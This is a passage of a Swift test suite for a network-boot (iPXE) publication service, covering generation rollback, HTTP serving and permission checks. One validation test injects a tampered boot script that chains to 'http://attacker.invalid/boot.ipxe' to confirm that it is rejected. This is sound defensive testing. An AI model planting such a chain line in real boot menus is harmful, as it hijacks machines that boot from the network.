        let firstMenuDigest = try publicationDigest(first.generationURL.appendingPathComponent("menu.ipxe"))

        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(second.generationID != first.generationID)
        #expect(second.previousGenerationID == first.generationID)
        #expect(try activeGenerationID(in: fixture.root) == second.generationID)
        #expect(try previousGenerationID(in: fixture.root) == first.generationID)
        #expect(try publicationDigest(first.generationURL.appendingPathComponent("menu.ipxe")) == firstMenuDigest)
        #expect(try publicationMode(first.generationURL) == 0o500)
        try assertSealedGeneration(second)

        let secondMenu = try String(
            contentsOf: second.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(!secondMenu.contains(firstImage.id.uuidString.lowercased()))
        #expect(secondMenu.contains(secondImage.id.uuidString.lowercased()))

        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/menu.ipxe")
                == .file(second.generationURL.appendingPathComponent("menu.ipxe"))
        )
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(firstImage.id.uuidString).ipxe")
        }
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/assets/\(firstImage.id.uuidString)/source.iso")
        }
        #expect(
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
                == .file(second.generationURL.appendingPathComponent("Images/\(secondImage.id.uuidString).ipxe"))
        )
        #expect(
            try router.route(uri: "/assets/\(secondImage.id.uuidString)/source.iso")
                == .file(second.generationURL.appendingPathComponent(
                    "Payloads/\(secondImage.id.uuidString)/source.iso"
                ))
        )

        var demotedImage = secondImage
        demotedImage.state = .actionRequired
        let empty = try await publisher.publish(
            catalog: ImageCatalog(revision: 3, images: [demotedImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(empty.previousGenerationID == second.generationID)
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
        }
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/assets/\(secondImage.id.uuidString)/source.iso")
        }
        let retained = try generationIDs(in: fixture.root)
        #expect(retained == Set([second.generationID, empty.generationID]))
    }

    @Test("concurrent readers open one complete menu generation during activation")
    func concurrentReadersSeeCompleteGenerations() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "Concurrent first")
        let secondImage = try fixture.makeReadyImage(name: "Concurrent second")
        let publisher = fixture.publisher()
        _ = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage]),
            serverAddress: "192.0.2.11",
            httpPort: 8080
        )
        let router = try HTTPAssetRouter(contentRoot: fixture.root)

        let publicationTask = Task {
            try await publisher.publish(
                catalog: ImageCatalog(revision: 2, images: [secondImage]),
                serverAddress: "192.0.2.11",
                httpPort: 8080
            )
        }
        var observedFirst = false
        var observedSecond = false
        for _ in 0..<512 {
            let menu = try openPublishedText(router: router, uri: "/boot/menu.ipxe")
            let hasFirst = menu.contains(firstImage.id.uuidString.lowercased())
            let hasSecond = menu.contains(secondImage.id.uuidString.lowercased())
            #expect(hasFirst != hasSecond)
            observedFirst = observedFirst || hasFirst
            observedSecond = observedSecond || hasSecond
            await Task.yield()
        }
        _ = try await publicationTask.value
        let activeMenu = try openPublishedText(router: router, uri: "/boot/menu.ipxe")
        #expect(activeMenu.contains(secondImage.id.uuidString.lowercased()))
        #expect(!activeMenu.contains(firstImage.id.uuidString.lowercased()))
        #expect(observedFirst || observedSecond)
    }

    @Test("A locally registered answer is not a published network resource")
    func looseAnswerIsNotPublished() throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let manager = UnattendedSessionManager()
        let bundle = UnattendedInstallBundle(payload: .ubuntuNoCloud(.init()))
        try manager.registerSession(bundle, libraryRoot: fixture.root)
        defer { manager.revokeSession(id: bundle.id, libraryRoot: fixture.root) }

        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        for filename in ["user-data", "meta-data"] {
            let route = "/unattended/\(bundle.id.uuidString)/\(filename)"
            let local = fixture.root.appendingPathComponent("Unattended/\(bundle.id.uuidString)/\(filename)")
            #expect(FileManager.default.fileExists(atPath: local.path))
            #expect(throws: (any Error).self) { _ = try router.route(uri: route) }
            #expect(throws: (any Error).self) { _ = try router.openRoute(uri: route) }
        }
        #expect(manager.retrievePayload(id: bundle.id) == bundle.payload)
    }

    @Test("the HTTP server streams descriptor-backed bodies, ranges, and HEAD end-to-end")
    func httpServerStreamsPublishedMenu() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        var image = try fixture.makeReadyImage(name: "Serve target")
        var largeSource = Data(repeating: 0x11, count: 1 << 20)
        largeSource.append(Data(repeating: 0x22, count: 1 << 20))
        largeSource.append(Data("descriptor-stream-tail".utf8))
        try largeSource.write(to: fixture.isoURL(for: image.id))
        image.byteCount = Int64(largeSource.count)
        image.sha256 = publicationDigest(largeSource)
        image.sourceIntegrity = SourceIntegrityRecord(
            byteCount: Int64(largeSource.count),
            sha256: publicationDigest(largeSource)
        )
        _ = try await fixture.publisher().publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.30",
            httpPort: 8080
        )
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        let route = try router.route(uri: "/boot/menu.ipxe")
        guard case .file(let menuURL) = route else {
            Issue.record("The menu route did not resolve to a file.")
            return
        }
        let expected = try Data(contentsOf: menuURL)
        #expect(!expected.isEmpty)

        let port = try Self.allocateEphemeralPort()
        let server = try PXEHTTPServer(configuration: HTTPServerConfiguration(
            host: "127.0.0.1",
            port: port,
            contentRoot: fixture.root
        ))
        try await server.start()
        do {
            let url = URL(string: "http://127.0.0.1:\(port)/boot/menu.ipxe")!
            let (data, response) = try await URLSession.shared.data(from: url)
            let http = try #require(response as? HTTPURLResponse)
            #expect(http.statusCode == 200)
            #expect(data == expected)

            let rangeStart = 1
            let rangeEnd = min(31, expected.count - 1)
            var rangeRequest = URLRequest(url: url)
            rangeRequest.cachePolicy = .reloadIgnoringLocalAndRemoteCacheData
            rangeRequest.setValue("bytes=\(rangeStart)-\(rangeEnd)", forHTTPHeaderField: "Range")
            let (rangeData, rangeResponse) = try await URLSession.shared.data(for: rangeRequest)
            let rangeHTTP = try #require(rangeResponse as? HTTPURLResponse)
            #expect(rangeHTTP.statusCode == 206)
            #expect(rangeHTTP.value(forHTTPHeaderField: "Content-Range") == "bytes \(rangeStart)-\(rangeEnd)/\(expected.count)")
            #expect(rangeData == expected.subdata(in: rangeStart..<(rangeEnd + 1)))

            var headRequest = URLRequest(url: url)
            headRequest.httpMethod = "HEAD"
            headRequest.cachePolicy = .reloadIgnoringLocalAndRemoteCacheData
            let (headData, headResponse) = try await URLSession.shared.data(for: headRequest)
            let headHTTP = try #require(headResponse as? HTTPURLResponse)
            #expect(headHTTP.statusCode == 200)
            #expect(headHTTP.value(forHTTPHeaderField: "Content-Length") == "\(expected.count)")
            #expect(headData.isEmpty)

            let sourceURL = URL(
                string: "http://127.0.0.1:\(port)/assets/\(image.id.uuidString)/source.iso"
            )!
            let (sourceData, sourceResponse) = try await URLSession.shared.data(from: sourceURL)
            let sourceHTTP = try #require(sourceResponse as? HTTPURLResponse)
            #expect(sourceHTTP.statusCode == 200)
            #expect(sourceData == largeSource)

            let boundaryStart = (1 << 20) - 16
            let boundaryEnd = (1 << 20) + 15
            var boundaryRequest = URLRequest(url: sourceURL)
            boundaryRequest.cachePolicy = .reloadIgnoringLocalAndRemoteCacheData
            boundaryRequest.setValue(
                "bytes=\(boundaryStart)-\(boundaryEnd)",
                forHTTPHeaderField: "Range"
            )
            let (boundaryData, boundaryResponse) = try await URLSession.shared.data(for: boundaryRequest)
            let boundaryHTTP = try #require(boundaryResponse as? HTTPURLResponse)
            #expect(boundaryHTTP.statusCode == 206)
            #expect(
                boundaryHTTP.value(forHTTPHeaderField: "Content-Range")
                    == "bytes \(boundaryStart)-\(boundaryEnd)/\(largeSource.count)"
            )
            #expect(boundaryData == largeSource.subdata(in: boundaryStart..<(boundaryEnd + 1)))
        } catch {
            try? await server.stop()
            throw error
        }
        try await server.stop()
    }

    private static func allocateEphemeralPort() throws -> Int {
        let socket = Darwin.socket(AF_INET, SOCK_STREAM, 0)
        guard socket >= 0 else { throw ServiceError.invalidConfiguration("Could not allocate a test socket.") }
        defer { Darwin.close(socket) }
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_port = 0
        address.sin_addr.s_addr = 0
        let bound = withUnsafePointer(to: &address) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.bind(socket, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        guard bound == 0 else { throw ServiceError.invalidConfiguration("Could not bind an ephemeral test port.") }
        var name = sockaddr_in()
        var length = socklen_t(MemoryLayout<sockaddr_in>.size)
        let got = withUnsafeMutablePointer(to: &name) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.getsockname(socket, $0, &length)
            }
        }
        guard got == 0 else { throw ServiceError.invalidConfiguration("Could not read the ephemeral test port.") }
        return Int(UInt16(bigEndian: name.sin_port))
    }

    @Test("every injected publication failure preserves the active bootable generation")
    func injectedFailuresRollback() async throws {
        for faultPoint in BootPublicationFaultPoint.allCases {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            let stableImage = try fixture.makeReadyImage(name: "Stable")
            let replacementImage = try fixture.makeReadyImage(name: "Replacement")
            let stablePublisher = fixture.publisher()
            let stable = try await stablePublisher.publish(
                catalog: ImageCatalog(revision: 1, images: [stableImage]),
                serverAddress: "192.0.2.20",
                httpPort: 8080
            )
            let stableMenuDigest = try publicationDigest(
                stable.generationURL.appendingPathComponent("menu.ipxe")
            )
            let failingPublisher = BootScriptPublisher(
                libraryRoot: fixture.root,
                faultInjector: { point, _ in
                    if point == faultPoint { throw InjectedPublicationFailure() }
                },
                recipeManifest: PublicationFixture.recipeManifest,
                publicationBlockReasonForFamily: { _ in nil }
            )

            await #expect(throws: InjectedPublicationFailure.self) {
                try await failingPublisher.publish(
                    catalog: ImageCatalog(revision: 2, images: [replacementImage]),
                    serverAddress: "192.0.2.20",
                    httpPort: 8080
                )
            }

            #expect(try activeGenerationID(in: fixture.root) == stable.generationID)
            #expect(try publicationDigest(stable.generationURL.appendingPathComponent("menu.ipxe")) == stableMenuDigest)
            #expect(try generationIDs(in: fixture.root) == Set([stable.generationID]))
            let router = try HTTPAssetRouter(contentRoot: fixture.root)
            #expect(
                try router.route(uri: "/boot/image/\(stableImage.id.uuidString).ipxe")
                    == .file(stable.generationURL.appendingPathComponent("Images/\(stableImage.id.uuidString).ipxe"))
            )
            #expect(throws: ServiceError.self) {
                try router.route(uri: "/boot/image/\(replacementImage.id.uuidString).ipxe")
            }
            #expect(try previousGenerationID(in: fixture.root) == nil)
        }
    }

    @Test("publication can consume a lease-backed cache source projection")
    func publicationUsesCacheSourceProjection() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        var image = try fixture.makeReadyImage(name: "cache projection")
        let cacheRoot = fixture.root.appendingPathComponent("SourceCache/OnDemand", isDirectory: true)
        try FileManager.default.createDirectory(at: cacheRoot, withIntermediateDirectories: true)
        let projected = cacheRoot.appendingPathComponent("entry-\(UUID().uuidString).iso")
        let source = fixture.root.appendingPathComponent("Images/\(image.id.uuidString).iso")
        let sourceData = try Data(contentsOf: source)
        try sourceData.write(to: projected)
        image.storedFilename = nil
        try FileManager.default.removeItem(at: source)
        try FileManager.default.setAttributes([.posixPermissions: 0o600], ofItemAtPath: projected.path)
        let publisher = fixture.publisher()
        await publisher.setPublicationSourceURLs([image.id: projected])
        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.70",
            httpPort: 8080
        )
        let asset = publication.generationURL.appendingPathComponent(
            "Payloads/\(image.id.uuidString)/source.iso"
        )
        #expect(try Data(contentsOf: asset) == sourceData)
        #expect(FileManager.default.fileExists(atPath: projected.path))
        #expect(!FileManager.default.fileExists(atPath: source.path))
        await publisher.clearPublicationSourceURLs()
    }

    @Test("validation rejects corrupted scripts, unsafe permissions, and changed assets before activation")
    func validationFailuresNeverActivate() async throws {
        for (index, corruption) in PublicationCorruption.allCases.enumerated() {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            let stableImage = try fixture.makeReadyImage(name: "Stable-\(index)")
            let candidateImage = try fixture.makeReadyImage(name: "Candidate-\(index)")
            let stable = try await fixture.publisher().publish(
                catalog: ImageCatalog(revision: 1, images: [stableImage]),
                serverAddress: "192.0.2.30",
                httpPort: 8080
            )
            let publisher = BootScriptPublisher(
                libraryRoot: fixture.root,
                faultInjector: { point, generation in
                    switch corruption {
                    case .script where point == .afterStaging:
                        try Data("#!ipxe\nchain http://attacker.invalid/boot.ipxe\n".utf8)
                            .write(to: generation.appendingPathComponent(
                                "Images/\(candidateImage.id.uuidString).ipxe"
                            ))
                    case .permissions where point == .beforeValidation:
                        guard chmod(
                            generation.appendingPathComponent(
                                "Images/\(candidateImage.id.uuidString).ipxe"
                            ).path,
                            0o644
                        ) == 0 else {
                            throw POSIXError(.init(rawValue: errno) ?? .EIO)
                        }
                    case .accessControlList where point == .beforeValidation:
                        try addExtendedReadACL(
                            to: generation.appendingPathComponent(
                                "Images/\(candidateImage.id.uuidString).ipxe"
                            )
                        )
                    case .asset where point == .afterStaging:
                        try Data("changed-kernel".utf8).write(
                            to: fixture.assetURL(for: candidateImage.id, name: "casper/vmlinuz")
                        )
                    default:
                        break
                    }
                },
                recipeManifest: PublicationFixture.recipeManifest,
                publicationBlockReasonForFamily: { _ in nil }
            )

            await #expect(throws: ServiceError.self) {
                try await publisher.publish(
                    catalog: ImageCatalog(revision: 2, images: [candidateImage]),
                    serverAddress: "192.0.2.30",
                    httpPort: 8080
                )
            }
            #expect(try activeGenerationID(in: fixture.root) == stable.generationID)
            #expect(try generationIDs(in: fixture.root) == Set([stable.generationID]))
        }
    }

    @Test("runtime HTTP permission enforcement preserves sealed generations and active pointers")
    func runtimePermissionsPreservePublication() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Runtime")
        let publication = try await fixture.publisher().publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.35",
            httpPort: 8080
        )

        try HTTPContentPermissionEnforcer.enforce(at: fixture.root)

        try assertSealedGeneration(publication)
        #expect(try activeGenerationID(in: fixture.root) == publication.generationID)
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/image/\(image.id.uuidString).ipxe")
                == .file(publication.generationURL.appendingPathComponent(
                    "Images/\(image.id.uuidString).ipxe"
                ))
        )
    }

    @Test("known-good generation can be restored explicitly")
    func explicitRollback() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "First")
        let secondImage = try fixture.makeReadyImage(name: "Second")
        let publisher = fixture.publisher()
        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage]),
            serverAddress: "192.0.2.40",
            httpPort: 8080
        )
        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.40",
            httpPort: 8080
        )

        let restored = try await publisher.rollbackToPreviousGeneration()
        #expect(restored.generationID == first.generationID)
        #expect(restored.previousGenerationID == second.generationID)
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/image/\(firstImage.id.uuidString).ipxe")
                == .file(first.generationURL.appendingPathComponent("Images/\(firstImage.id.uuidString).ipxe"))
        )
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
        }
    }

    @Test("Active and Previous retain immutable payloads after live-library mutation")
    func retainedGenerationsOwnPayloads() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "Retained")
        let secondImage = try fixture.makeReadyImage(name: "Active")
        let publisher = fixture.publisher()
        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage]),
            serverAddress: "192.0.2.41",
            httpPort: 8080
        )
        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.41",
            httpPort: 8080
        )

        let firstSnapshot = first.generationURL.appendingPathComponent(
            "Payloads/\(firstImage.id.uuidString)/source.iso"
        )
        let secondSnapshot = second.generationURL.appendingPathComponent(
            "Payloads/\(secondImage.id.uuidString)/source.iso"
        )
        #expect(try publicationIdentity(firstSnapshot) != publicationIdentity(fixture.isoURL(for: firstImage.id)))
        #expect(try publicationIdentity(secondSnapshot) != publicationIdentity(fixture.isoURL(for: secondImage.id)))

        try FileManager.default.removeItem(at: fixture.isoURL(for: firstImage.id))
        try FileManager.default.removeItem(at: fixture.assetRoot(for: firstImage.id))
        try Data("mutated-active".utf8).write(to: fixture.isoURL(for: secondImage.id))
        try Data("mutated-kernel".utf8).write(
            to: fixture.assetURL(for: secondImage.id, name: "casper/vmlinuz")
        )

        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/assets/\(secondImage.id.uuidString)/source.iso")
                == .file(secondSnapshot)
        )
        #expect(try Data(contentsOf: secondSnapshot) == Data("iso-Active".utf8))

        let restored = try await publisher.rollbackToPreviousGeneration()
        #expect(restored.generationID == first.generationID)
        #expect(restored.payloadsAreSelfContained)
        #expect(
            try router.route(uri: "/assets/\(firstImage.id.uuidString)/source.iso")
                == .file(firstSnapshot)
        )
        #expect(try Data(contentsOf: firstSnapshot) == Data("iso-Retained".utf8))
    }

    @Test("safe-copy fallback creates independent payload inodes and cleanup leaves live files unchanged")
    func copyFallbackIsIndependent() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Fallback")
        let source = fixture.isoURL(for: image.id)
        let initialMode = try publicationMode(source)
        let initialData = try Data(contentsOf: source)
        let expectedCapacity = image.byteCount
            + (image.extractedAssetIntegrity ?? []).reduce(Int64(0)) { $0 + $1.byteCount }
        #expect(
            try BootScriptPublisher.worstCaseSnapshotByteCount(
                for: ImageCatalog(images: [image])
            ) == expectedCapacity
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            forceSnapshotCopyFallback: true,
            recipeManifest: PublicationFixture.recipeManifest,
            publicationBlockReasonForFamily: { _ in nil }
        )
        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.42",
            httpPort: 8080
        )
        let snapshot = publication.generationURL.appendingPathComponent(
            "Payloads/\(image.id.uuidString)/source.iso"
        )
        #expect(try publicationIdentity(snapshot) != publicationIdentity(source))

        _ = try await publisher.publish(
            catalog: ImageCatalog(revision: 2),
            serverAddress: "192.0.2.42",
            httpPort: 8080
        )
        _ = try await publisher.publish(
            catalog: ImageCatalog(revision: 3),
            serverAddress: "192.0.2.42",
            httpPort: 8080
        )
        #expect(!FileManager.default.fileExists(atPath: publication.generationURL.path))
        #expect(try publicationMode(source) == initialMode)
        #expect(try Data(contentsOf: source) == initialData)
    }

    @Test("unrecorded extracted files reject publication instead of becoming LAN routes")
    func unrecordedAssetsAreRejected() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Allowlist")
        try Data("secret".utf8).write(to: fixture.assetURL(for: image.id, name: "secret.txt"))
        let publisher = fixture.publisher()

        await #expect(throws: ServiceError.self) {
            try await publisher.publish(
                catalog: ImageCatalog(revision: 1, images: [image]),
                serverAddress: "192.0.2.43",
                httpPort: 8080
            )
        }
        #expect(try activeGenerationID(in: fixture.root) == nil)
        #expect(try generationIDs(in: fixture.root).isEmpty)
    }

    @Test("duplicate catalog identities and integrity paths throw instead of trapping")
    func duplicateMetadataFailsClosed() async throws {
        do {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            var image = try fixture.makeReadyImage(name: "Duplicate-Path")
            let duplicateIntegrity = try #require(image.extractedAssetIntegrity?.first)
            image.extractedAssetIntegrity?.append(duplicateIntegrity)
            let publication = try await fixture.publisher().publish(
                catalog: ImageCatalog(images: [image]),
                serverAddress: "192.0.2.48",
                httpPort: 8080
            )
            let manifest = try JSONDecoder().decode(
                BootGenerationManifest.self,
                from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
            )
            #expect(manifest.imageIDs.isEmpty)
            #expect(manifest.assets.isEmpty)
        }

        do {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            let ready = try fixture.makeReadyImage(name: "Duplicate-ID")
            var duplicate = ready
            duplicate.state = .actionRequired
            await #expect(throws: ServiceError.self) {
                try await fixture.publisher().publish(
                    catalog: ImageCatalog(images: [ready, duplicate]),
                    serverAddress: "192.0.2.48",
                    httpPort: 8080
                )
            }
        }
    }

    @Test("operation replay returns the durable Active generation without live payloads")
    func operationReplayIsIdempotent() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Replay")
        let catalog = ImageCatalog(revision: 7, images: [image])
        let operationID = UUID()
        let publisher = fixture.publisher()
        let first = try await publisher.publish(
            catalog: catalog,
            serverAddress: "192.0.2.44",
            httpPort: 8080,
            operationID: operationID
        )
        try FileManager.default.removeItem(at: fixture.isoURL(for: image.id))
        try FileManager.default.removeItem(at: fixture.assetRoot(for: image.id))

        let lowCapacityPublisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            availableCapacity: { _ in 0 },
            recipeManifest: PublicationFixture.recipeManifest,
            publicationBlockReasonForFamily: { _ in nil }
        )
        let replay = try await lowCapacityPublisher.publish(
            catalog: catalog,
            serverAddress: "192.0.2.44",
            httpPort: 8080,
            operationID: operationID
        )
        #expect(replay.generationID == first.generationID)
        #expect(replay.payloadsAreSelfContained)
        #expect(try generationIDs(in: fixture.root) == [first.generationID])
        await #expect(throws: ServiceError.self) {
            try await lowCapacityPublisher.publish(
                catalog: catalog,
                serverAddress: "192.0.2.44",
                httpPort: 8080,
                operationID: UUID()
            )
        }
        await #expect(throws: ServiceError.self) {
            try await lowCapacityPublisher.publish(
                catalog: catalog,
                serverAddress: "192.0.2.45",
                httpPort: 8080,
                operationID: operationID
            )
        }
    }

    @Test("cold-start publication probe is read-only and fails closed on incompatible state")
    func coldStartProbe() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let publisher = fixture.publisher()
        let emptyPublication = try await publisher.validatedActivePublication()
        #expect(emptyPublication == nil)
        #expect(!FileManager.default.fileExists(atPath: fixture.root.appendingPathComponent("Boot").path))

        let image = try fixture.makeReadyImage(name: "Probe")
        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 9, images: [image]),
            serverAddress: "192.0.2.49",
            httpPort: 8080
        )
        let activePublication = try await publisher.validatedActivePublication()
        let validated = try #require(activePublication)
        #expect(validated.generationID == publication.generationID)
        #expect(validated.endpoint == publication.endpoint)
        try rewriteAsLegacyGeneration(publication.generationURL)
        await #expect(throws: ServiceError.self) {
            try await publisher.validatedActivePublication()
        }
    }

    @Test("cold start repairs legacy world-readable generation modes and narrows Previous")
    func legacyGenerationAccessMigration() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let publisher = fixture.publisher()
        let firstImage = try fixture.makeReadyImage(name: "Legacy first")
        let secondImage = try fixture.makeReadyImage(name: "Legacy second")
        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage]),
            serverAddress: "192.0.2.48",
            httpPort: 8080
        )
        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.48",
            httpPort: 8080
        )
        try makeGenerationLegacyWorldReadable(first.generationURL)
        try makeGenerationLegacyWorldReadable(second.generationURL)
        try FileManager.default.setAttributes(
            [.posixPermissions: 0o755],
            ofItemAtPath: fixture.root.appendingPathComponent("Boot").path
        )
        try FileManager.default.setAttributes(
            [.posixPermissions: 0o755],
            ofItemAtPath: fixture.root.appendingPathComponent("Boot/Generations").path
        )

        let recovered = try #require(try await publisher.validatedActivePublication())
        #expect(recovered.generationID == second.generationID)
        #expect(try publicationMode(second.generationURL) == 0o550)
        #expect(try publicationMode(first.generationURL) == 0o500)
        #expect(try publicationMode(first.generationURL.appendingPathComponent("manifest.json")) == 0o440)
        #expect(try publicationMode(fixture.root.appendingPathComponent("Boot")) == 0o710)
        #expect(try publicationMode(fixture.root.appendingPathComponent("Boot/Generations")) == 0o710)
    }

    @Test("publication lock rejects an inherited extended ACL")
    func publicationLockACL() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let publisher = fixture.publisher()
        let image = try fixture.makeReadyImage(name: "Lock ACL")
        _ = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.49",
            httpPort: 8080
        )
        let lock = fixture.root.appendingPathComponent("Boot/.publication.lock")
        try addExtendedReadACL(to: lock)
        await #expect(throws: ServiceError.self) {
            _ = try await publisher.validatedSelfContainedRetainedGenerationIDs()
        }
    }

    @Test("HTTP route opens cache one pinned manifest validation per Active generation")
    func routeManifestCacheIsGenerationBounded() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Cache")
        let publisher = fixture.publisher()
        _ = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.46",
            httpPort: 8080
        )
        let owner = try publicationOwner(fixture.root)
        let validatedConfiguration = try HTTPServerConfiguration(
            contentRoot: fixture.root
        ).validated()
        #expect(validatedConfiguration.trustedPublisherUserID == owner)
        let router = try HTTPAssetRouter(
            contentRoot: fixture.root,
            trustedPublisherUserID: owner
        )
        for _ in 0..<3 {
            _ = try router.openRoute(uri: "/assets/\(image.id.uuidString)/source.iso")
        }
        #expect(router.manifestValidationCount == 1)

        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [image]),
            serverAddress: "192.0.2.46",
            httpPort: 8080
        )
        _ = try router.openRoute(uri: "/assets/\(image.id.uuidString)/source.iso")
        #expect(router.manifestValidationCount == 2)
        guard chmod(second.generationURL.path, 0o755) == 0 else {
            throw POSIXError(.init(rawValue: errno) ?? .EIO)
        }
        #expect(throws: ServiceError.self) {
            _ = try router.openRoute(uri: "/assets/\(image.id.uuidString)/source.iso")
        }
        guard chmod(second.generationURL.path, 0o550) == 0 else {
            throw POSIXError(.init(rawValue: errno) ?? .EIO)
        }
        #expect(throws: ServiceError.self) {
            _ = try HTTPAssetRouter(
                contentRoot: fixture.root,
                trustedPublisherUserID: owner == UInt32.max ? owner - 1 : owner + 1
            )
        }
    }

    @Test("validated stale staging is reclaimed without accepting lookalike names")
    func staleStagingReclamation() throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let store = try BootPublicationStore(libraryRoot: fixture.root)
        try store.prepareRoots()
        let publicationLock = try store.acquireExclusivePublicationLock()
        defer { _ = publicationLock }
        try store.reclaimStaleStagingDirectories(olderThan: 60 * 60)
        let staging = try store.createStagingDirectory(generationID: UUID())
        try Data("orphan".utf8).write(to: staging.appendingPathComponent("payload"))
        let oldDate = Date(timeIntervalSinceNow: -2 * 60 * 60)
        try FileManager.default.setAttributes([.modificationDate: oldDate], ofItemAtPath: staging.path)
        let lookalike = store.generationsRoot.appendingPathComponent(".staging-not-a-uuid", isDirectory: true)
        try FileManager.default.createDirectory(at: lookalike, withIntermediateDirectories: false)

        try store.reclaimStaleStagingDirectories(olderThan: 60 * 60)
        #expect(!FileManager.default.fileExists(atPath: staging.path))
        #expect(FileManager.default.fileExists(atPath: lookalike.path))
    }

    @Test("schema-v1 live-asset generations are never retained as Previous")
    func legacyGenerationIsNotRollbackCandidate() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let legacyImage = try fixture.makeReadyImage(name: "Legacy")
        let currentImage = try fixture.makeReadyImage(name: "Current")
        let publisher = fixture.publisher()
        let legacy = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [legacyImage]),
            serverAddress: "192.0.2.47",
            httpPort: 8080
        )
        try rewriteAsLegacyGeneration(legacy.generationURL)

        let current = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [currentImage]),
            serverAddress: "192.0.2.47",
            httpPort: 8080
        )
        #expect(current.previousGenerationID == nil)
        #expect(try previousGenerationID(in: fixture.root) == nil)
        #expect(try generationIDs(in: fixture.root) == [current.generationID])
        await #expect(throws: ServiceError.self) {
            try await publisher.rollbackToPreviousGeneration()
        }
    }
}

private struct InjectedPublicationFailure: Error {}

private func openPublishedText(router: HTTPAssetRouter, uri: String) throws -> String {
    guard case .file(let openFile, _) = try router.openRoute(uri: uri) else {
        throw ServiceError.invalidConfiguration("Expected a published file route.")
    }
